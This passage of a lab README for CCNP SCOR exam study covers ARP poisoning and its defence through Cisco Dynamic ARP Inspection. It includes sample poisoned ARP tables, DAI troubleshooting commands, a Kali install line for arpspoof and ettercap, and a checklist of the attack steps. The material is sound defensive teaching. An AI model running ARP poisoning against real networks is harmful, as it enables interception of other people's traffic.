Internet  192.168.1.55           -   000c.29xx.xx55  ARPA   GigabitEthernet0/0
Internet  192.168.1.183          5   000c.29xx.xx83  ARPA   GigabitEthernet0/0  ← Correct PC MAC
```

---

### Poisoned ARP Tables (During Attack)

#### PC ARP Table (Poisoned)

```bash
# Windows - POISONED
C:\> arp -a

Interface: 192.168.1.183 --- 0xb
  Internet Address      Physical Address      Type
  192.168.1.55         aa-bb-cc-dd-ee-ff     dynamic   ← WRONG! Attacker's MAC

# Linux - POISONED
$ arp -n

Address                  HWtype  HWaddress           Flags Mask            Iface
192.168.1.55            ether   aa:bb:cc:dd:ee:ff   C                     eth0  ← POISONED!
```

**Detection Indicators:**
- ✅ MAC address for gateway has changed
- ✅ Age shows as 0 or very low (recently updated)
- ✅ MAC address doesn't match known hardware vendor

---

#### Router ARP Table (Poisoned)

```cisco
Router# show ip arp

Protocol  Address          Age (min)  Hardware Addr   Type   Interface
Internet  192.168.1.183          0   aabb.ccdd.eeff  ARPA   GigabitEthernet0/0  ← WRONG!
                                       ↑
                                Attacker's MAC instead of PC's MAC
```

---

### ARP Table After DAI is Enabled

With DAI active, poisoned ARP entries are **prevented**:

```cisco
! Switch drops spoofed ARP packets
Switch# show ip arp inspection statistics

 Vlan      Forwarded        Dropped     DHCP Drops      ACL Drops
 ----      ---------        -------     ----------      ---------
    1           1245            156            156              0

! Legitimate ARP entries remain
Router# show ip arp

Protocol  Address          Age (min)  Hardware Addr   Type   Interface
Internet  192.168.1.183          5   000c.29xx.xx83  ARPA   GigabitEthernet0/0  ← CORRECT!
                                       ↑
                                Legitimate PC MAC (not poisoned)
```

---

## 🔍 Troubleshooting

### Issue 1: DAI Not Blocking Attacks

**Symptoms:**
- arpspoof attacks succeeding
- ARP tables still being poisoned
- No drops in DAI statistics

**Diagnosis:**
```cisco
Switch# show ip arp inspection vlan 1
Switch# show ip arp inspection interfaces
Switch# show ip dhcp snooping binding
```

**Possible Causes and Solutions:**

| Problem | Solution |
|---------|----------|
| DAI not enabled on VLAN | `Switch(config)# ip arp inspection vlan 1` |
| Attacker port is trusted | Remove trust: `Switch(config-if)# no ip arp inspection trust` |
| DHCP snooping not enabled | `Switch(config)# ip dhcp snooping vlan 1` |
| No DHCP bindings | Ensure clients get IPs via DHCP or use ARP ACL |
| Validations not enabled | `Switch(config)# ip arp inspection validate src-mac dst-mac ip` |

---

### Issue 2: Legitimate Devices Being Blocked

**Symptoms:**
- Valid clients cannot communicate
- ARP packets dropped for legitimate traffic
- Increased dropped packets in statistics

**Diagnosis:**
```cisco
Switch# show ip arp inspection log
Switch# show ip arp inspection statistics
Switch# show ip dhcp snooping binding
```

**Solutions:**

```cisco
! For static IP devices - create ARP ACL
Switch(config)# arp access-list STATIC-HOSTS
Switch(config-arp-nacl)# permit ip host 192.168.1.100 mac host 000c.29xx.xx01
Switch(config-arp-nacl)# exit
Switch(config)# ip arp inspection filter STATIC-HOSTS vlan 1

! For DHCP devices - verify DHCP snooping
Switch# show ip dhcp snooping binding

! If binding missing, force DHCP renewal on client
# Windows: ipconfig /release && ipconfig /renew
# Linux: sudo dhclient -r eth0 && sudo dhclient eth0
```

---

### Issue 3: Ports Constantly Going Err-Disabled

**Symptoms:**
- Ports frequently err-disabled
- Even legitimate devices triggering err-disable
- High number of rate limit violations

**Diagnosis:**
```cisco
Switch# show errdisable detect
Switch# show ip arp inspection interfaces
Switch# show interfaces status err-disabled
```

**Solutions:**

```cisco
! Increase rate limit
Switch(config)# interface fastethernet 0/5
Switch(config-if)# ip arp inspection limit rate 30 burst interval 2

! For wireless APs or high-traffic ports
Switch(config-if)# ip arp inspection limit rate 100

! Verify current settings
Switch# show ip arp inspection interfaces fastethernet 0/5
```

---

### Issue 4: DHCP Snooping Binding Table Empty

**Symptoms:**
- DAI drops all traffic
- `show ip dhcp snooping binding` shows no entries
- All ARP packets fail validation

**Diagnosis:**
```cisco
Switch# show ip dhcp snooping binding
Switch# show ip dhcp snooping
```

**Solutions:**

```cisco
! Ensure DHCP snooping is enabled
Switch(config)# ip dhcp snooping
Switch(config)# ip dhcp snooping vlan 1

! Trust port to DHCP server
Switch(config)# interface gigabitethernet 0/24
Switch(config-if)# ip dhcp snooping trust

! Force clients to renew DHCP
! (Client side - depends on OS)

! For static IPs - use ARP ACL instead
Switch(config)# arp access-list STATIC-HOSTS
Switch(config-arp-nacl)# permit ip host 192.168.1.55 mac host 000c.29xx.xx55
```

---

### Issue 5: ARP ACL Not Working

**Symptoms:**
- Static IP devices blocked despite ARP ACL
- ACL drops showing in statistics
- ARP ACL configured but not matching

**Diagnosis:**
```cisco
Switch# show ip arp inspection
Switch# show arp access-list
Switch# show ip arp inspection statistics
```

**Solutions:**

```cisco
! Verify ARP ACL syntax
Switch# show arp access-list STATIC-HOSTS

! Ensure ACL is applied to VLAN
Switch(config)# ip arp inspection filter STATIC-HOSTS vlan 1

! Check MAC address format (use . not : or -)
! WRONG: permit ip host 192.168.1.55 mac host 00:0c:29:xx:xx:55
! CORRECT: permit ip host 192.168.1.55 mac host 000c.29xx.xx55

! Verify MAC address
Switch# show mac address-table | include 192.168.1.55
```

---

## 💻 Lab Requirements

### Hardware Requirements

**Minimum Configuration:**
- 1x Cisco Catalyst switch (2960, 3560, 3750, or higher)
- 1x Router or Layer 3 switch (for gateway)
- 1x Kali Linux machine (attacker)
- 1x Client machine - Windows or Linux (victim)
- Ethernet cables (Cat5e or better)

**Recommended Configuration:**
- 1x Cisco Catalyst 3560 or 3750 switch
- 1x Cisco Router (2901, 4331, or virtual CSR1000v)
- 1x Kali Linux VM (4GB RAM, 2 vCPU)
- 2x Client VMs (Windows 10 and Ubuntu)
- GNS3 or EVE-NG for virtualization

---

### Software Requirements

#### Kali Linux (Attacker)

```bash
# Update system
sudo apt update && sudo apt upgrade -y

# Install required tools
sudo apt install -y \
    dsniff \
    arpspoof \
    ettercap-graphical \
    wireshark \
    tcpdump \
    nmap \
    netdiscover

# Verify installations
arpspoof -h
ettercap --version
wireshark --version
```

---

#### Cisco IOS Requirements

| Feature | Minimum IOS Version | Recommended |
|---------|---------------------|-------------|
| **DHCP Snooping** | 12.2(55)SE | 15.0 or higher |
| **Dynamic ARP Inspection** | 12.2(55)SE | 15.0 or higher |
| **IP Source Guard** | 12.2(55)SE | 15.0 or higher |

**Verify IOS Version:**
```cisco
Switch# show version
Cisco IOS Software, C2960 Software (C2960-LANBASEK9-M), Version 15.0(2)SE11
```

---

### Network Prerequisites

✅ All devices on same Layer 2 network (same broadcast domain)  
✅ Basic IP connectivity verified between all devices  
✅ DHCP server operational (can be router's DHCP service)  
✅ Console or SSH access to switch  
✅ Administrative access to all devices  

---

### Virtualization Platforms

**Supported:**
- **GNS3** - Best for Cisco device emulation
- **EVE-NG** - Enterprise-grade network emulation
- **Packet Tracer** - Limited DAI support (check version)
- **VMware Workstation/ESXi** - For VMs
- **VirtualBox** - Free alternative

---

## 📚 CCNP SCOR Exam Topics

This lab covers the following **CCNP SCOR 350-701** exam objectives:

### 3.0 Network Security (20%)

#### 3.2 Configure and verify network infrastructure security methods

**Specifically:**
- ✅ **3.2.a Layer 2 methods**
  - Dynamic ARP Inspection (DAI) ⭐ **HIGH PRIORITY**
  - DHCP Snooping (prerequisite for DAI)
  - Port security
  - Integration of security features

---

### Exam Topic Breakdown

| Topic | Exam Weight | Lab Coverage | Importance |
|-------|-------------|--------------|------------|
| **DAI Configuration** | HIGH | ✅ Complete | CRITICAL |
| **DAI Verification** | HIGH | ✅ Complete | CRITICAL |
| **DAI Troubleshooting** | MEDIUM | ✅ Complete | IMPORTANT |
| **ARP ACL** | MEDIUM | ✅ Complete | IMPORTANT |
| **Rate Limiting** | MEDIUM | ✅ Complete | IMPORTANT |
| **Trust Configuration** | HIGH | ✅ Complete | CRITICAL |
| **DHCP Snooping Integration** | HIGH | ✅ Complete | CRITICAL |
| **Understanding Attacks** | MEDIUM | ✅ Complete | IMPORTANT |

---

### Exam Preparation Checklist

**Configuration Skills:**
- [ ] Enable DAI on VLANs
- [ ] Configure trusted and untrusted ports
- [ ] Set up ARP rate limiting
- [ ] Create and apply ARP ACLs
- [ ] Enable validation options
- [ ] Configure err-disable recovery
- [ ] Integrate with DHCP snooping

**Verification Skills:**
- [ ] `show ip arp inspection`
- [ ] `show ip arp inspection interfaces`
- [ ] `show ip arp inspection statistics`
- [ ] `show ip arp inspection log`
- [ ] `show errdisable detect`
- [ ] `show interfaces status err-disabled`

**Troubleshooting Skills:**
- [ ] Diagnose why DAI isn't blocking attacks
- [ ] Fix legitimate traffic being dropped
- [ ] Resolve err-disabled issues
- [ ] Troubleshoot DHCP snooping integration
- [ ] Debug ARP ACL problems

---

### Study Tips for SCOR 350-701

1. **Understand the attack first** - Know how ARP poisoning works before learning DAI
2. **Lab practice is essential** - Reading alone isn't enough; configure DAI multiple times
3. **Know the dependencies** - DAI requires DHCP snooping (or ARP ACL)
4. **Master verification commands** - You'll need these on the exam
5. **Practice troubleshooting** - Common issues are frequently tested
6. **Understand trust boundaries** - Know which ports should be trusted
7. **Rate limiting is critical** - Know default values and how to adjust them

---

## 📖 Additional Resources

### Official Cisco Documentation

- [Dynamic ARP Inspection Configuration Guide](https://www.cisco.com/c/en/us/td/docs/switches/lan/catalyst2960/software/release/12-2_55_se/configuration/guide/scg_2960/swdynarp.html)
- [CCNP Security SCOR 350-701 Exam Topics](https://learningnetwork.cisco.com/s/scor-exam-topics)
- [Cisco Layer 2 Security Best Practices](https://www.cisco.com/c/en/us/support/docs/switches/catalyst-6500-series-switches/116904-configure-catalyst-00.html)

---

### Training Resources

**Official Cisco:**
- [CCNP Security SCOR 350-701 Official Cert Guide](https://www.ciscopress.com/store/ccnp-security-securing-networks-with-cisco-firepower-9780136595380)
- [Cisco Learning Network](https://learningnetwork.cisco.com/)

**Video Training:**
- [INE CCNP Security Training](https://ine.com/collections/ccnp-security-training)
- [CBT Nuggets - CCNP Security SCOR](https://www.cbtnuggets.com/certification-playlist/cisco-ccnp-security)
- [NetworkChuck - ARP Poisoning Demo](https://www.youtube.com/c/NetworkChuck)

---

### Security Tools Documentation

- [dsniff Suite Documentation](https://www.monkey.org/~dugsong/dsniff/)
- [Ettercap Official Guide](https://www.ettercap-project.org/documentation.html)
- [Wireshark User Guide](https://www.wireshark.org/docs/wsug_html_chunked/)
- [arpspoof Man Page](https://linux.die.net/man/8/arpspoof)

---

### Community Resources

- [Reddit r/ccnp](https://www.reddit.com/r/ccnp/)
- [Cisco Community Forums](https://community.cisco.com/)
- [NetworkLessons.com - DAI Tutorial](https://networklessons.com/cisco/ccnp-switch/dynamic-arp-inspection)
- [PacketLife.net - Cheat Sheets](https://packetlife.net/library/cheat-sheets/)

---

## ⚠️ Legal and Ethical Disclaimer

### CRITICAL WARNING - READ CAREFULLY

The attack techniques and tools demonstrated in this repository are for **EDUCATIONAL PURPOSES ONLY** and should only be used in:

✅ **Authorized laboratory environments you own**  
✅ **Corporate networks with explicit written permission**  
✅ **Educational institutions under supervision**  
✅ **Professional penetration testing with signed contracts**  
✅ **CCNP SCOR exam preparation labs**  

---

### Illegal Activities

**UNAUTHORIZED use of ARP poisoning is ILLEGAL** and may result in:

⚖️ **Federal criminal prosecution** (Computer Fraud and Abuse Act - CFAA)  
⚖️ **State-level computer crime charges**  
⚖️ **Civil lawsuits** for damages and losses  
⚖️ **Academic expulsion** from educational institutions  
⚖️ **Loss of professional certifications** (including CCNP)  
⚖️ **Employment termination** and career damage  
⚖️ **Financial penalties** and restitution  

---

### Ethical Guidelines

When conducting security testing:

1. ✅ **Always obtain written authorization** before testing any network
2. ✅ **Define clear scope** and stay within authorized boundaries
3. ✅ **Minimize impact** to production systems and users
4. ✅ **Report findings responsibly** to appropriate parties
5. ✅ **Maintain confidentiality** of all discovered vulnerabilities
6. ✅ **Follow responsible disclosure** timelines
7. ✅ **Document all activities** for accountability
8. ✅ **Use test data only** - never access real user data

---

### Certification Ethics

Cisco certification holders must adhere to:

- [Cisco Certification and Confidentiality Agreement](https://www.cisco.com/c/en/us/training-events/training-certifications/certifications/cisco-certification-program-agreement.html)
- Professional responsibility in using security knowledge
- Ethical conduct when working with network infrastructure
- Reporting security vulnerabilities through proper channels

**Violation of these agreements can result in certification revocation.**

---

## 🤝 Contributing

Contributions to improve this educational resource are welcome!

### How to Contribute

1. Fork the repository
2. Create a feature branch (`git checkout -b feature/improvement`)
3. Commit your changes (`git commit -am 'Add DAI troubleshooting scenario'`)
4. Push to the branch (`git push origin feature/improvement`)
5. Create a Pull Request

### Contribution Guidelines

- All content must be educational and legal
- Provide clear documentation and explanations
- Include verification steps for all configurations
- Test commands before submission
- Follow Cisco IOS command syntax standards
- Add screenshots where helpful
- Update README if adding new sections

---

## 📄 License

This educational material is provided for learning and CCNP SCOR 350-701 certification preparation.

**License Type:** Educational Use License  
**Copyright:** © 2025 CCNP Security Lab Series  
**Usage:** Free for educational and non-commercial purposes  
**Restrictions:** No commercial use without permission  

---

## 📧 Contact and Support

### Questions or Issues?

- **GitHub Issues:** [Report an issue](https://github.com/yourusername/ccnp-scor-dai-lab/issues)
- **Discussions:** [Join the discussion](https://github.com/yourusername/ccnp-scor-dai-lab/discussions)
- **Email:** scor-labs@example.com

### Reporting Security Vulnerabilities

If you discover a security vulnerability in the lab setup or documentation, please report it responsibly:

📧 **Security Email:** security@example.com  
🔒 **PGP Key:** Available upon request  

---

## 🎓 Acknowledgments

Special thanks to:

- **Cisco Systems** - For comprehensive documentation and certification programs
- **Kali Linux Team** - For providing essential security testing tools
- **dsniff Project** - For network auditing tools
- **CCNP Community** - For shared knowledge and support
- **Security Researchers** - For discovering and responsibly disclosing vulnerabilities
- **Educational Institutions** - For promoting ethical hacking education

---

## 📊 Lab Statistics

| Metric | Value |
|--------|-------|
| **Difficulty Level** | Intermediate-Advanced |
| **Estimated Completion Time** | 4-6 hours |
| **CCNP SCOR Exam Relevance** | ⭐⭐⭐⭐⭐ (CRITICAL) |
| **Hands-On Practice** | 75% |
| **Theory Coverage** | 25% |
| **Attack Scenarios** | 2 (Unidirectional + Bidirectional) |
| **Defense Techniques** | 1 (DAI with multiple validation methods) |
| **Configuration Complexity** | Medium |
| **Troubleshooting Scenarios** | 5 |

---

## ✅ Lab Completion Checklist

### Setup Phase
- [ ] Lab topology built and verified
- [ ] All devices powered on and accessible
- [ ] Basic IP connectivity confirmed
- [ ] DHCP server operational
- [ ] Kali Linux attack tools installed

### Attack Phase
- [ ] Network reconnaissance completed (nmap, arp -a)
- [ ] Targets identified (192.168.1.55, 192.168.1.183)
- [ ] IP forwarding enabled on attacker
- [ ] Unidirectional ARP poisoning executed
- [ ] Bidirectional ARP poisoning executed
- [ ] ARP tables verified as poisoned
- [ ] Traffic interception confirmed (tcpdump/Wireshark)
- [ ] Screenshots captured for documentation

### Defense Phase
- [ ] DHCP snooping configured as prerequisite
- [ ] DAI enabled on VLANs
- [ ] Trusted ports configured (router)
- [ ] Untrusted ports configured (clients)
- [ ] ARP rate limiting applied
- [ ] All validation options enabled
- [ ] ARP ACL created (for static IPs)
- [ ] Err-disable recovery configured
- [ ] Configuration saved

### Verification Phase
- [ ] DAI global status verified
- [ ] Interface trust status confirmed
- [ ] Rate limits checked
- [ ] ARP poisoning attack re-attempted
- [ ] Attack blocked by DAI
- [ ] Attacker port err-disabled
- [ ] Statistics reviewed
- [ ] Logs examined
- [ ] Port recovery tested

### Documentation
- [ ] Lab report completed
- [ ] Screenshots organized
- [ ] Configuration backed up
- [ ] Lessons learned documented
- [ ] Troubleshooting notes taken

---

## 🎯 Key Takeaways

After completing this lab, you should understand:

1. ✅ **ARP is inherently insecure** - No built-in authentication or validation
2. ✅ **ARP poisoning enables MITM** - Attacker can intercept all traffic
3. ✅ **DAI validates ARP packets** - Prevents spoofed ARP from being accepted
4. ✅ **DHCP snooping is prerequisite** - DAI relies on binding table
5. ✅ **Trust boundaries are critical** - Wrong configuration defeats security
6. ✅ **Rate limiting protects switches** - Prevents resource exhaustion
7. ✅ **Multiple validation layers** - src-mac, dst-mac, ip all add security
8. ✅ **Err-disable provides containment** - Isolates attacking devices
9. ✅ **Layer 2 security is foundational** - Must secure before Layer 3+
10. ✅ **Defense in depth matters** - Combine DAI with port security, 802.1X, etc.

---

**🔒 Remember: Understanding attacks makes you a better defender. Use this knowledge to protect networks, not to harm them.**

**Good luck with your CCNP SCOR 350-701 exam! 🚀**
